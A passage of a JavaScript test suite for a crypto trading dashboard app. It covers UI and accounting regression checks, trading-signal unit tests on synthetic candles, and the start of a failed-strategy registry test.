    const ume = html.slice(html.indexOf("function updateMachineElo()"), html.indexOf("function learnFromTrade"));
    expect(ume.includes("renderEloArena()")).toBe(true);
  });

  it("floor manager handles a 503 from /api/claude honestly instead of printing undefined", () => {
    const start = html.indexOf("async function sendVoiceCommand");
    expect(start > 0).toBe(true);
    const fn = html.slice(start, start + 7000);
    expect(fn.includes("if (!res.ok)")).toBe(true);
    expect(fn.includes("GROQ_API_KEY_NOT_CONFIGURED")).toBe(true);
    expect(fn.includes("AI offline — no API key")).toBe(true);
    expect(fn.includes("if (aiLive) status.textContent = 'Connected & Ready'")).toBe(true);
  });

  it("floor manager status does not claim connection before any command", () => {
    expect(html.includes('<div class="va-status" id="vaStatus">Connected & Ready</div>')).toBe(false);
    expect(html.includes('<div class="va-status" id="vaStatus">Standby</div>')).toBe(true);
  });
});

describe("Walkthrough Fixes II — Findings 1–12 (2026-12-01)", () => {
  const fs = require("fs");
  const html = fs.readFileSync("index.html", "utf8");
  const server = fs.readFileSync("server.js", "utf8");
  const earn = fs.readFileSync("earn-dashboard.js", "utf8");
  const acoustic = fs.readFileSync("ACOUSTIC_CORE.js", "utf8");

  it("F1: checkExit is single-flight (flag set before the first await, cleared on a null quote)", () => {
    const start = html.indexOf("async function checkExit");
    expect(start > 0).toBe(true);
    const fn = html.slice(start, start + 1500);
    expect(fn.includes("if(pos.status!=='open'||pos._closing) return;")).toBe(true);
    expect(fn.includes("pos._closing=true;")).toBe(true);
    expect(fn.includes("if(!exitPrice){ pos._closing=false; return; }")).toBe(true);
  });

  it("F1: the time-exit timer re-arms itself on a missed quote instead of a one-shot retry", () => {
    const start = html.indexOf("pos.exitTimer = setTimeout(async function timeExit()");
    expect(start > 0).toBe(true);
    const fn = html.slice(start, start + 1400);
    expect(fn.includes("pos.exitTimer = setTimeout(timeExit, 30000);")).toBe(true);
    expect(fn.includes("setTimeout(() => { if(pos.status==='open') checkExit(pos, bot); }, 30000)")).toBe(false);
  });

  it("F1: the stale NOTE no longer claims the timer is display-only; a manual close exists", () => {
    expect(html.includes("the timer is an ELAPSED-TIME display only")).toBe(false);
    expect(html.includes("function closePositionNow(botId)")).toBe(true);
    expect(html.includes("pos._earlyExitReason='MANUAL'")).toBe(true);
    expect(html.includes('id="opClose-${bot.id}"')).toBe(true);
    expect(html.includes("Closes in ${m}:")).toBe(true);
  });

  it("F2: new bots inherit global AUTO and the bus defaults instead of factory defaults", () => {
    const start = html.indexOf("function addBot()");
    expect(start > 0).toBe(true);
    const fn = html.slice(start, start + 2500);
    expect(fn.includes("auto:_ghAutoOn&&!safetyCoolingActive()")).toBe(true);
    expect(fn.includes("bet:audToUsd(_busDefaults.amtAud)")).toBe(true);
    expect(fn.includes("autoDelay:_busDefaults.delay")).toBe(true);
    expect(fn.includes("stopLossPct:_busDefaults.sl")).toBe(true);
    expect(fn.includes("takeProfitPct:_busDefaults.tp")).toBe(true);
    expect(fn.includes("scheduleAuto(bot);")).toBe(true);
    expect(html.includes("let _busDefaults={amtAud:1.00,delay:5000,sl:20,tp:50,personality:null};")).toBe(true);
    expect(html.includes("auto:false,")).toBe(false);
  });

  it("F2: every bus setter updates the new-bot defaults", () => {
    expect(html.includes("_busDefaults.amtAud = amt;")).toBe(true);
    expect(html.includes("_busDefaults.delay = ms;")).toBe(true);
    expect(html.includes("_busDefaults.sl = pct;")).toBe(true);
    expect(html.includes("_busDefaults.tp = pct;")).toBe(true);
    expect(html.includes("_busDefaults.personality = val;")).toBe(true);
  });

  it("F3: one function owns the header balance, and reserved stakes are shown", () => {
    const start = html.indexOf("function updateGlobalBalance()");
    expect(start > 0).toBe(true);
    const fn = html.slice(start, start + 800);
    expect(fn.includes("updateLiveBalance();")).toBe(true);
    expect(fn.includes("balEl.textContent=fmtUSD(balance,2);")).toBe(false);
    expect(html.includes("Reserved in open trades:")).toBe(true);
    expect(html.includes("in open trades`")).toBe(true);
    expect(html.includes("function fmtSmallUsd(v)")).toBe(true);
  });

  it("F4: the vote tally derives its denominator from the voters, and Risk is labelled veto-only", () => {
    expect(html.includes("const VOTER_COUNT = 4;")).toBe(true);
    expect(html.includes("${maxVotes}/${VOTER_COUNT} voting agents")).toBe(true);
    expect(html.includes("`${maxVotes}/4")).toBe(false);
    expect(html.includes("${maxVotes}/4 agents agree")).toBe(false);
    expect(html.includes('title="Veto only — Risk does not vote in the tally"')).toBe(true);
    expect(html.includes("cEl.textContent+=' · no filings'")).toBe(true);
  });

  it("F5: earn panels fall back to the trade logger's address and send the session id", () => {
    expect(earn.includes("window.getCurrentUserAddress()")).toBe(true);
    expect(earn.includes("ta_demo_address")).toBe(true);
    expect(earn.includes("function sessionHeaders()")).toBe(true);
    expect(earn.includes("{ headers: sessionHeaders() }")).toBe(true);
    expect(html.includes("localStorage.getItem('tradeArenaTrades')")).toBe(false);
    expect(html.includes("querySelectorAll('.bot-card')")).toBe(false);
    expect(html.includes("const trades = closedTrades.filter(t => t.method !== 'HOLD');")).toBe(true);
  });

  it("F5b: earn panels refresh on login/session-ready and never cache a stale address", () => {
    // 2026-12-12: top TRADE LOG stayed on "Connect a wallet" through a
    // 76-trade demo run — panels loaded before login and nothing told
    // them the demo address/session had landed.
    expect(earn.includes("if (state.address) return state.address;")).toBe(false);
    expect(earn.includes("window.addEventListener('taSessionReady'")).toBe(true);
    expect(html.includes("new CustomEvent('taSessionReady')")).toBe(true);
  });

  it("F6: bus amount uses fmtAUD (no double conversion) and the footer is a persistent summary", () => {
    expect(html.includes("_busStatus(`All ${bots.length} bots → ${fmtAUD(amt)} per trade`)")).toBe(true);
    expect(html.includes("_busStatus(`All ${bots.length} bots → ${fmtAUD(val, 2)} per trade`)")).toBe(true);
    expect(html.includes("function updateBusSummary()")).toBe(true);
    expect(html.includes("per round")).toBe(true);
    expect(html.includes("setTimeout(() => { updateBusSummary(); }, 3000);")).toBe(true);
  });

  it("F7: the matrix is updated from the live bots, and the result overlay auto-hides", () => {
    expect(html.includes("function updateMatrix()")).toBe(true);
    expect(html.includes("count.textContent=(bots.length||0)+' ACTIVE'")).toBe(true);
    expect(html.includes("updateMatrix();")).toBe(true);
    expect(html.includes("rEl._hideTimer=setTimeout(()=>{ rEl.classList.remove('show'); }, 45000);")).toBe(true);
  });

  it("F8: narrow layout wraps the header, contains horizontal overflow, and keeps reels + AUTO in compact mode", () => {
    expect(html.includes(".gh-controls{display:flex;align-items:center;gap:5px;flex-wrap:wrap;flex-shrink:1;min-width:0}")).toBe(true);
    expect(html.includes("html { overflow-y: auto; overflow-x: hidden; height: 100%; }")).toBe(true);
    expect(html.includes("@media(max-width:640px){.bot-grid{grid-template-columns:repeat(auto-fill,minmax(230px,1fr))}}")).toBe(true);
    expect(html.includes(".fleet-view .m-reels,\n.fleet-view .m-reel {\n  height: 54px;\n}")).toBe(true);
    expect(html.includes(".fleet-view .m-controls .spin-btn,")).toBe(true);
  });

  it("F9: the build strip says DEMO/paper in demo mode, never LIVE", () => {
    expect(server.includes("mode === 'DRY_RUN' ? 'DEMO · paper' : mode")).toBe(true);
    expect(html.includes("v4.0.0-local · DEMO</span>")).toBe(true);
  });

  it("F10: one audio control set — the ACOUSTIC duplicate is removed and both engines stay in sync", () => {
    expect(html.includes("document.getElementById('acoustic-ctrl')?.remove();")).toBe(true);
    expect(html.includes("window.__avControlsInjected = true;")).toBe(true);
    expect(html.includes('id="fxBtn"')).toBe(true);
    expect(acoustic.includes("if (window.__avControlsInjected) return;")).toBe(true);
    expect(acoustic.includes("if (typeof SFX !== 'undefined' && SFX.enabled !== CONFIG.sfx.enabled) SFX.toggle();")).toBe(true);
    expect(acoustic.includes("if (typeof VOICE !== 'undefined' && VOICE.enabled !== CONFIG.voice.enabled) VOICE.toggle();")).toBe(true);
    expect(acoustic.includes("function syncAvButtons()")).toBe(true);
  });

  it("F11: the safety limit input is step-valid, has inline feedback, and a toast exists", () => {
    expect(html.includes('id="dailyLossLimitInput" value="50" min="1" max="10000" step="1"')).toBe(true);
    expect(html.includes('id="safetyLimitMsg"')).toBe(true);
    expect(html.includes("Daily loss limit is already $")).toBe(true);
    expect(html.includes("alert(`Daily loss limit updated to")).toBe(false);
    expect(html.includes("function showToast(msg, type)")).toBe(true);
    expect(html.includes("Effective Limit: $${effLimit.toFixed(2)}")).toBe(true);
  });

  it("Duplicates: one position id threads spin → swap → open, and the swap handler upserts on it", () => {
    expect(html.includes("const positionId = String(Date.now()) + '_' + Math.random().toString(36).slice(2, 8);")).toBe(true);
    expect(html.includes("positionId\n            });")).toBe(true);
    expect(html.includes("openPosition(bot,decision,entryPrice,bot.bet,volumeUsd,priceChangePct15m,onchain,positionId)")).toBe(true);
    expect(html.includes("id: positionId || Date.now()+Math.random()")).toBe(true);
    expect(server.includes("const logCall = positionId ? db.upsertTradeLog.bind(db) : db.addTradeLog.bind(db);")).toBe(true);
    expect(html.includes("second:'2-digit'")).toBe(true);
    expect(html.includes("#${String(t.id).slice(-4)}")).toBe(true);
  });

  it("F12: MoonPay and Monte Carlo are present locally; the floor manager fails closed honestly", () => {
    const moonpay = fs.readFileSync("moonpay-client.js", "utf8");
    expect(moonpay.includes("async function moonpayInit()")).toBe(true);
    expect(moonpay.includes("async function openDepositFlow(amount)")).toBe(true);
    expect(html.includes("Deposit $50")).toBe(true);
    expect(html.includes("Monte Carlo")).toBe(true);
    expect(server.includes("monteCarloService")).toBe(true);
    expect(server.includes("GROQ_API_KEY_NOT_CONFIGURED")).toBe(true);
    expect(html.includes("AI offline — no API key")).toBe(true);
  });
});

describe("Accounting reconciliation (2026-12-13)", () => {
  const fs = require("fs");
  const html = fs.readFileSync("index.html", "utf8");
  const earn = fs.readFileSync("earn-dashboard.js", "utf8");
  const server = fs.readFileSync("server.js", "utf8");
  const accounting = require("./services/portfolio-accounting");

  it("paperSummary splits paper from on-chain and sums only closed paper P&L", () => {
    const s = accounting.paperSummary([
      { status: "CLOSED", pnl: 1.5, details: { onchain: false } },
      { status: "CLOSED", pnl: -0.5, details: { onchain: false } },
      { status: "OPEN", pnl: 99, details: { onchain: false } },
      { status: "CLOSED", pnl: 7, details: { onchain: true } },
      { status: "CLOSED", pnl: 7, details: {} },
      null,
    ]);
    expect(s.paperTradeCount).toBe(3);
    expect(s.onchainTradeCount).toBe(2);
    expect(s.paperClosedCount).toBe(2);
    expect(s.paperRealizedUsd).toBe(1);
  });

  it("accounting endpoint reports the paper split alongside real P&L", () => {
    expect(server.includes("...accounting.paperSummary(history)")).toBe(true);
    expect(earn.includes("Paper trades are excluded from REAL P")).toBe(true);
    expect(earn.includes("data.paperRealizedUsd")).toBe(true);
  });

  it("REAL P&L panel and trade log use the AUD formatter like the rest of the UI", () => {
    expect(earn.includes("aud(data.realized)")).toBe(true);
    expect(earn.includes("money(data.realized)")).toBe(false);
    expect(earn.includes("aud(pnl)")).toBe(true);
    // Matrix pad and exit-result amounts were plain USD while bot cards
    // showed AUD, so per-bot sums disagreed by the FX rate.
    expect(html.includes("${fmtUSD(pnl,2)}")).toBe(true);
    expect(html.includes("$${pnl.toFixed(2)}")).toBe(false);
    expect(html.includes("amtEl.textContent='+'+fmtUSD(pos.netPnl,2)")).toBe(true);
  });

  it("header shows equity (cash + reserved + unrealised) and labels scopes", () => {
    expect(html.includes("const displayBalance=balance+reserved+unrealised;")).toBe(true);
    expect(html.includes("Realised P&L (session): ${fmtUSD(totalPnl, 2)}")).toBe(true);
    expect(html.includes("balEl.title=`Realised: ${fmtUSD(balance, 2)}")).toBe(false);
    expect(html.includes("Realised (session): ${fmtUSD(bot.pnl,2)}")).toBe(true);
    expect(html.includes("all-time log (header/per-bot are session)")).toBe(true);
  });

  it("header labels equity visibly and wallet line as US$ cash-only", () => {
    // Equity math was fixed in 14a20361 but only explained in a tooltip;
    // the wallet line was an unlabelled plain-$ figure that read as the
    // balance while A$ equity sat flat (13 Dec 2026 re-test).
    expect(html.includes("EQUITY (cash + open stakes + unrealised)")).toBe(true);
    expect(html.includes('id="ghEquityBreakdown"')).toBe(true);
    expect(html.includes("Cash ${fmtUSD(balance,2)} · Reserved in open trades ${fmtUSD(reserved,2)} · Unrealised ${fmtUSD(unrealised,2)}")).toBe(true);
    expect(html.includes("'🔗 Wallet cash (on-chain): US$'")).toBe(true);
    expect(html.includes("'🔗 $' + Number(usdBalance")).toBe(false);
  });

  it("REAL P&L heading itself says it excludes paper", () => {
    expect(html.includes("📊 REAL P&amp;L (excludes paper)")).toBe(true);
    expect(html.includes("paper/demo trades are not counted in REAL P&amp;L")).toBe(true);
  });

  it("per-bot 20-open cap is visible on the card and clears below cap", () => {
    // The old ticker-only "Book full" was overwritten by startTicker's
    // rotating last-trade line every ~3s, so openings stopped silently.
    expect(html.includes("const MAX_OPEN_PER_BOT = 20;")).toBe(true);
    expect(html.includes('id="mcap-${bot.id}"')).toBe(true);
    expect(html.includes("⏸ BOOK FULL — ${n}/${MAX_OPEN_PER_BOT} open · waiting on exits")).toBe(true);
    // Ticker tick checks the cap before the rotating lines, and the
    // badge clears (empty text, no .show) once below cap.
    const ticker = html.slice(html.indexOf("function startTicker"), html.indexOf("function startTicker") + 1200);
    expect(ticker.includes("if(updateBotCapBadge(bot))")).toBe(true);
    expect(html.includes("badge.textContent=full?")).toBe(true);
    expect(html.includes("badge.classList.toggle('show',full)")).toBe(true);
    // Header tick keeps badges current as positions open/close.
    expect(html.includes("bots.forEach(b=>updateBotCapBadge(b))")).toBe(true);
  });

  it("a close persists even if the bot/result card is gone", () => {
    const start = html.indexOf("async function checkExit");
    const fn = html.slice(start, start + 6000);
    expect(fn.includes("if(bot) bot.pnl += pos.netPnl;")).toBe(true);
    expect(fn.includes("saveTradeLogToDb(pos, 'close')")).toBe(true);
    const show = html.slice(html.indexOf("function showExitResult"), html.indexOf("function showExitResult") + 6000);
    expect(show.includes("saveTradeLogToDb(pos, 'close')")).toBe(false);
  });
});

async function run() {
  let lastSuite = null;

  for (const test of tests) {
    if (test.suite !== lastSuite) {
      lastSuite = test.suite;
      console.log(`\n📋 ${lastSuite}`);
    }

    try {
      await test.fn();
      console.log(`   ✅ ${test.name}`);
    } catch (error) {
      testFailures += 1;
      console.error(`   ❌ ${test.name}: ${error.message}`);
    }
  }

  console.log("\n" + "=".repeat(50));
  console.log("🧪 TRADE ARENA TEST SUITE");
  console.log("=".repeat(50));

  if (testFailures > 0) {
    console.error(`❌ Test suite failed with ${testFailures} failure(s).`);
    process.exitCode = 1;
  } else {
    console.log("✅ Test suite passed with 0 failures.");
  }

  console.log("=".repeat(50) + "\n");

  process.exit(process.exitCode || 0);
}

// Phase 4 — Signal Definitions unit tests (SNIPPET — merge into tests.js).
//
// Self-contained pure-function reference implementations of the Phase 4
// signal definitions (see quant-lab/PHASE4_SIGNAL_DEFINITIONS.md). The
// Python lab (lab/phase4.py + strategies/*) is the backtest
// implementation; these JS functions are the same definitions with the
// same thresholds, written so the repo suite can pin them on synthetic
// candle series. If the two ever disagree, the prereg text governs and
// both must be fixed.
//
// Harness notes (Phase 3 lessons, pinned here too): the suite's custom
// `expect` has NO `.not` — use `.includes(...)).toBe(false)` and friends.
// Thresholds are strict inequalities throughout, matching the preregs.

describe("Phase 4 — Signal Definitions (Engine 8 + MFIN)", () => {
  // ── Shared pure helpers (mirror lab/phase4.py) ──────────────────────
  // candles: { open, high, low, close, volume[], timestamp[] } arrays.
  function candlesFrom(closes, opts) {
    opts = opts || {};
    const spread = opts.spread != null ? opts.spread : 0.002;
    const out = { open: [], high: [], low: [], close: closes.slice(), timestamp: [] };
    for (let i = 0; i < closes.length; i++) {
      const c = closes[i];
      out.open.push(c);
      out.high.push(c * (1 + spread));
      out.low.push(c * (1 - spread));
      out.timestamp.push(1700000000000 + i * 86400000);
    }
    if (opts.volume) out.volume = opts.volume.slice();
    return out;
  }

  function sma(values, period) {
    const out = new Array(values.length).fill(null);
    for (let i = period - 1; i < values.length; i++) {
      let s = 0;
      for (let j = i - period + 1; j <= i; j++) s += values[j];
      out[i] = s / period;
    }
    return out;
  }

  function stdev(values, period) {
    const out = new Array(values.length).fill(null);
    for (let i = period - 1; i < values.length; i++) {
      const m = sma(values, period)[i];
      let s = 0;
      for (let j = i - period + 1; j <= i; j++) s += (values[j] - m) * (values[j] - m);
      out[i] = Math.sqrt(s / (period - 1));
    }
    return out;
  }

  // Bollinger bandwidth BBW = 4*sd20/sma20; squeeze[i] is true when
  // BBW[i] is below the 20th percentile of the trailing 20 BBW values.
  function bollingerSqueeze(closes) {
    const m20 = sma(closes, 20);
    const sd20 = stdev(closes, 20);
    const bbw = closes.map((_, i) =>
      m20[i] == null || sd20[i] == null ? null : (4 * sd20[i]) / m20[i]);
    const out = new Array(closes.length).fill(false);
    for (let i = 39; i < closes.length; i++) {
      const window = bbw.slice(i - 19, i + 1).filter((v) => v != null);
      if (window.length < 20) continue;
      const sorted = window.slice().sort((a, b) => a - b);
      const p20 = sorted[Math.floor(0.2 * (sorted.length - 1))];
      out[i] = bbw[i] < p20;
    }
    return out;
  }

  function trailingSum(values, n) {
    const out = new Array(values.length).fill(null);
    for (let i = n - 1; i < values.length; i++) {
      let s = 0;
      for (let j = i - n + 1; j <= i; j++) s += values[j];
      out[i] = s;
    }
    return out;
  }

  function firedInWindow(flags, i, n) {
    for (let j = Math.max(0, i - n + 1); j <= i; j++) if (flags[j]) return true;
    return false;
  }

  // ── Signal definitions (prereg thresholds, verbatim) ────────────────
  // QLC (R116): squeeze in trailing 7d AND V7 < 0.8 * V7(-7d) AND close > SMA20.
  function qlcFires(candles, i) {
    if (i < 39 || !candles.volume) return false;
    const squeeze = bollingerSqueeze(candles.close);
    if (!firedInWindow(squeeze, i, 7)) return false;
    const v7 = trailingSum(candles.volume, 7);
    if (v7[i] == null || v7[i - 7] == null) return false;
    if (!(v7[i] < 0.8 * v7[i - 7])) return false;
    const m20 = sma(candles.close, 20);
    return candles.close[i] > m20[i];
  }

  // Volatility Singularity (R117): squeeze in trailing 14d AND volume
  // spike (>2x 20d mean daily volume) in trailing 7d AND |R7| > 5%.
  // Returns +1 (long), -1 (short), 0 (no signal).
  function singularitySignal(candles, i) {
    if (i < 39 || !candles.volume) return 0;
    const squeeze = bollingerSqueeze(candles.close);
    if (!firedInWindow(squeeze, i, 14)) return 0;
    const mean20 = sma(candles.volume, 20);
    let spike = false;
    for (let j = Math.max(0, i - 6); j <= i; j++) {
      if (mean20[j] != null && candles.volume[j] > 2 * mean20[j]) spike = true;
    }
    if (!spike) return 0;
    const r7 = candles.close[i] / candles.close[i - 7] - 1;
    if (Math.abs(r7) <= 0.05) return 0;
    return r7 > 0 ? 1 : -1;
  }

  // Liquidity Exhaustion Reversal (R118): |R7| > 10% AND V7 < V7(-7d).
  // Returns +1 (long = fade a down-move), -1 (short = fade an up-move), 0.
  function exhaustionSignal(candles, i) {
    if (i < 14 || !candles.volume) return 0;
    const r7 = candles.close[i] / candles.close[i - 7] - 1;
    if (Math.abs(r7) <= 0.1) return 0;
    const v7 = trailingSum(candles.volume, 7);
    if (v7[i] == null || v7[i - 7] == null) return 0;
    if (!(v7[i] < v7[i - 7])) return 0;
    return r7 > 0 ? -1 : 1;
  }

  // MFIN #3 computable core: squeeze in trailing 7d AND volume
  // contraction (V7 < 0.8 * V7(-7d)). No direction — covered by QLC.
  function mfin3Fires(candles, i) {
    if (i < 39 || !candles.volume) return false;
    const squeeze = bollingerSqueeze(candles.close);
    if (!firedInWindow(squeeze, i, 7)) return false;
    const v7 = trailingSum(candles.volume, 7);
    if (v7[i] == null || v7[i - 7] == null) return false;
    return v7[i] < 0.8 * v7[i - 7];
  }

  // ── Synthetic series ────────────────────────────────────────────────
  // Flat 40 bars then a rise: no squeeze (bandwidth is 0 on flat bars,
  // so BBW is not BELOW its own 20th percentile — flat is the floor).
  function flatCloses() { const c = []; for (let i = 0; i < 60; i++) c.push(100); return c; }
  // 20 noisy bars (±3) then 20 quiet bars (±0.05): the quiet stretch is
  // a genuine squeeze — its bandwidth sits far below the 20th percentile
  // of a trailing window that still contains noisy bars.
  function noisyThenQuietCloses() {
    const c = [];
    for (let i = 0; i < 20; i++) c.push(100 + 3 * Math.sin(i));
    for (let i = 0; i < 20; i++) c.push(100 + 0.05 * Math.sin(i));
    return c;
  }
  // Quiet stretch then a short sharp rise (4 bars, +2 each): squeeze
  // fired in the last 7d, breakout above SMA20. The rise is short so the
  // quiet days stay inside the 7d squeeze window.
  function compressThenRiseCloses() {
    const c = noisyThenQuietCloses();
    for (let i = 0; i < 4; i++) c.push(100 + (i + 1) * 2);
    return c;
  }
  function compressThenFallCloses() {
    const c = noisyThenQuietCloses();
    for (let i = 0; i < 4; i++) c.push(100 - (i + 1) * 2);
    return c;
  }
  // Sharp 7-day rise / fall on the quiet base (exhaustion setups).
  function spikeUpCloses() {
    const c = noisyThenQuietCloses();
    for (let i = 0; i < 7; i++) c.push(100 + (i + 1) * 2);
    return c;
  }
  function spikeDownCloses() {
    const c = noisyThenQuietCloses();
    for (let i = 0; i < 7; i++) c.push(100 - (i + 1) * 2);
    return c;
  }
  function decliningVolume(n, start) {
    const v = [];
    for (let i = 0; i < n; i++) v.push(start * Math.pow(0.92, i));
    return v;
  }
  function flatVolume(n) { return new Array(n).fill(1000); }

  // ── Bollinger squeeze primitive ─────────────────────────────────────
  it("bollingerSqueeze: flat series never squeezes (bandwidth is at its own floor)", () => {
    const sq = bollingerSqueeze(flatCloses());
    expect(sq.includes(true)).toBe(false);
  });

  it("bollingerSqueeze: quiet stretch squeezes, growing-volatility stretch does not", () => {
    const quiet = noisyThenQuietCloses();
    // Amplitude grows steadily, so the latest bandwidth is above its own
    // trailing 20th percentile — no squeeze at the end.
    const growing = [];
    for (let i = 0; i < 40; i++) growing.push(100 + 0.1 * i * Math.sin(i));
    expect(bollingerSqueeze(quiet).slice(39).includes(true)).toBe(true);
    expect(bollingerSqueeze(growing).slice(39).includes(true)).toBe(false);
  });

  it("bollingerSqueeze: needs 40 bars before it can fire", () => {
    const short = bollingerSqueeze(compressThenRiseCloses().slice(0, 30));
    expect(short.includes(true)).toBe(false);
  });

  // ── QLC (R116) ──────────────────────────────────────────────────────
  it("qlcFires: compression + contracting volume + breakout fires; flat volume does not", () => {
    const closes = compressThenRiseCloses();
    const n = closes.length;
    const withDecline = candlesFrom(closes, { volume: decliningVolume(n, 1000) });
    const withFlat = candlesFrom(closes, { volume: flatVolume(n) });
    // Last bar: squeezed in the last 7d, volume contracted, close > SMA20.
    expect(qlcFires(withDecline, n - 1)).toBe(true);
    // Same prices, flat volume: the contraction leg fails.
    expect(qlcFires(withFlat, n - 1)).toBe(false);
  });

  it("qlcFires: no breakout, no fire (close below SMA20)", () => {
    const closes = compressThenFallCloses(); // short fall after the quiet stretch
    const n = closes.length;
    const c = candlesFrom(closes, { volume: decliningVolume(n, 1000) });
    expect(qlcFires(c, n - 1)).toBe(false);
  });

  it("qlcFires: returns false without volume data or below 40 bars", () => {
    const closes = compressThenRiseCloses();
    expect(qlcFires(candlesFrom(closes), closes.length - 1)).toBe(false);
    expect(qlcFires(candlesFrom(closes.slice(0, 30),
      { volume: decliningVolume(30, 1000) }), 29)).toBe(false);
  });

  // ── Volatility Singularity (R117) ───────────────────────────────────
  it("singularitySignal: squeeze + volume spike + big up-move returns +1", () => {
    const closes = spikeUpCloses();
    const n = closes.length;
    const vols = flatVolume(n);
    vols[n - 1] = 5000; // spike on the last bar (>2x the 20d mean)
    const c = candlesFrom(closes, { volume: vols });
    expect(singularitySignal(c, n - 1)).toBe(1);
  });

  it("singularitySignal: same setup with a big down-move returns -1", () => {
    const closes = spikeDownCloses();
    const n = closes.length;
    const vols = flatVolume(n);
    vols[n - 1] = 5000;
    const c = candlesFrom(closes, { volume: vols });
    expect(singularitySignal(c, n - 1)).toBe(-1);
  });

  it("singularitySignal: no volume spike, no signal; small move, no signal", () => {
    const closes = spikeUpCloses();
    const n = closes.length;
    const noSpike = candlesFrom(closes, { volume: flatVolume(n) });
    expect(singularitySignal(noSpike, n - 1)).toBe(0);
    const small = noisyThenQuietCloses();
    for (let i = 0; i < 7; i++) small.push(100 + i * 0.2); // +1.2% over 7d
    const m = small.length;
    const vols = flatVolume(m);
    vols[m - 1] = 5000;
    expect(singularitySignal(candlesFrom(small, { volume: vols }), m - 1)).toBe(0);
  });

  it("singularitySignal: |R7| just below 5% does not fire, just above does (strict >)", () => {
    // R7 ≈ +4.85% (below) vs ≈ +5.05% (above); squeeze + spike both hold.
    function moveBy(step) {
      const closes = noisyThenQuietCloses();
      for (let i = 0; i < 7; i++) closes.push(100 + (i + 1) * step);
      const n = closes.length;
      const vols = flatVolume(n);
      vols[n - 1] = 5000;
      return candlesFrom(closes, { volume: vols });
    }
    const below = moveBy(0.7);
    const above = moveBy(0.73);
    expect(singularitySignal(below, below.close.length - 1)).toBe(0);
    expect(singularitySignal(above, above.close.length - 1)).toBe(1);
  });

  // ── Liquidity Exhaustion Reversal (R118) ────────────────────────────
  it("exhaustionSignal: big up-move on declining volume fades short (-1)", () => {
    const closes = spikeUpCloses(); // +14% over 7d
    const n = closes.length;
    const c = candlesFrom(closes, { volume: decliningVolume(n, 1000) });
    expect(exhaustionSignal(c, n - 1)).toBe(-1);
  });

  it("exhaustionSignal: big down-move on declining volume fades long (+1)", () => {
    const closes = spikeDownCloses();
    const n = closes.length;
    const c = candlesFrom(closes, { volume: decliningVolume(n, 1000) });
    expect(exhaustionSignal(c, n - 1)).toBe(1);
  });

  it("exhaustionSignal: big move on RISING volume does not fire", () => {
    const closes = spikeUpCloses();
    const n = closes.length;
    const rising = [];
    for (let i = 0; i < n; i++) rising.push(1000 * Math.pow(1.08, i));
    const c = candlesFrom(closes, { volume: rising });
    expect(exhaustionSignal(c, n - 1)).toBe(0);
  });

  it("exhaustionSignal: |R7| just below 10% does not fire, just above does (strict >)", () => {
    // R7 ≈ +9.75% (below) vs ≈ +10.1% (above); volume declining in both.
    function moveBy(step) {
      const closes = noisyThenQuietCloses();
      for (let i = 0; i < 7; i++) closes.push(100 + (i + 1) * step);
      const n = closes.length;
      return candlesFrom(closes, { volume: decliningVolume(n, 1000) });
    }
    const below = moveBy(1.4);
    const above = moveBy(1.45);
    expect(exhaustionSignal(below, below.close.length - 1)).toBe(0);
    expect(exhaustionSignal(above, above.close.length - 1)).toBe(-1);
  });

  // ── MFIN #3 core + double-counting ──────────────────────────────────
  it("mfin3Fires: squeeze + volume contraction fires without any breakout leg", () => {
    const closes = compressThenRiseCloses();
    const n = closes.length;
    const c = candlesFrom(closes, { volume: decliningVolume(n, 1000) });
    expect(mfin3Fires(c, n - 1)).toBe(true);
  });

  it("mfin3Fires and qlcFires agree on the shared core: MFIN #3 fires whenever QLC's first two legs hold", () => {
    // Falling prices: MFIN #3 core fires (compression + vacuum) but QLC
    // does not (no upward breakout) — the interaction has no direction
    // of its own, which is why it is covered by R116, not separately
    // numbered. This pins the documented relationship, not a trade.
    const closes = compressThenFallCloses();
    const n = closes.length;
    const c = candlesFrom(closes, { volume: decliningVolume(n, 1000) });
    expect(mfin3Fires(c, n - 1)).toBe(true);
    expect(qlcFires(c, n - 1)).toBe(false);
  });

  it("QLC and Singularity volume legs are disjoint by construction", () => {
    // One volume series cannot be both contracting (<0.8x prior 7d) and
    // spiking (>2x 20d mean) on the same bar in a way that satisfies
    // both rules: declining volume fails the spike leg, so a QLC
    // firing cannot also be a Singularity firing on the same bar.
    const closes = compressThenRiseCloses();
    const n = closes.length;
    const c = candlesFrom(closes, { volume: decliningVolume(n, 1000) });
    expect(qlcFires(c, n - 1)).toBe(true);
    expect(singularitySignal(c, n - 1)).toBe(0);
  });
});

// Phase 4 — Failed-strategy blocklist (for the coordinator to merge into tests.js).
// Place after the Phase 3 describe block. Uses the ambient describe/it/expect
// harness (custom expect — no `.not`). The loader is a singleton, so every
// test that mutates its map snapshots and restores it; nothing here writes
// to strategies/custom/ or touches the running server.

describe("Phase 4 — Failed-Strategy Blocklist", () => {
  const fs = require("fs");
  const os = require("os");
  const path = require("path");
  const loader = require("./strategies/loader.js");
  const registry = require("./strategies/failed-strategy-registry.js");
  const failedStrategies = require("./strategies/failed-strategies.json");

  function saveStrategies() {
    return new Map(loader.strategies);
  }

  function restoreStrategies(saved) {
    loader.strategies.clear();
    for (const [id, strategy] of saved) loader.strategies.set(id, strategy);
  }

  function risingCandles(n) {
    const out = [];
    for (let i = 0; i < n; i++) out.push({ close: 100 + i, high: 101 + i, low: 99 + i });
    return out;
  }

  // A renamed copy of the failed trend family: new id, new name, same
  // parameter signature and indicator fingerprint as validated-trend.js.
  function renamedTrendModule() {
    return {
      info: {
        name: "Momentum Master 3000",
        description: "SMA crossover with RSI confirm and regime filter and ATR stops",
        version: "1.0.0",
        parameters: {
          fastPeriod: { type: "number", default: 10 },
          slowPeriod: { type: "number", default: 30 },
          rsiPeriod: { type: "number", default: 14 },
          rsiConfirm: { type: "boolean", default: true },
          allowedRegimes: { type: "array", default: ["BULL", "BEAR"] },
          atrPeriod: { type: "number", default: 14 },
          stopAtrMult: { type: "number", default: 1 },
          takeProfitMult: { type: "number", default: 2 },
          maxHoldBars: { type: "number", default: 24 },
          riskPct: { type: "number", default: 0.01 },
        },
      },
      execute: async () => ({ signal: "HOLD", confidence: 0, size: 0 }),
    };
  }

  // ── Registry coverage ────────────────────────────────────────────────

  it("registry contains all 16 Engine 9 families plus the lab-derived ones", () => {
    expect(failedStrategies.families.length).toBe(18);
    expect(failedStrategies.families.filter((f) => f.engine9).length).toBe(16);
    const ids = failedStrategies.families.map((f) => f.id);
    expect(ids.includes("trend-4h-btc-eth")).toBe(true);
    expect(ids.includes("funding-carry")).toBe(true);
    expect(ids.includes("cross-dex-arb")).toBe(true);
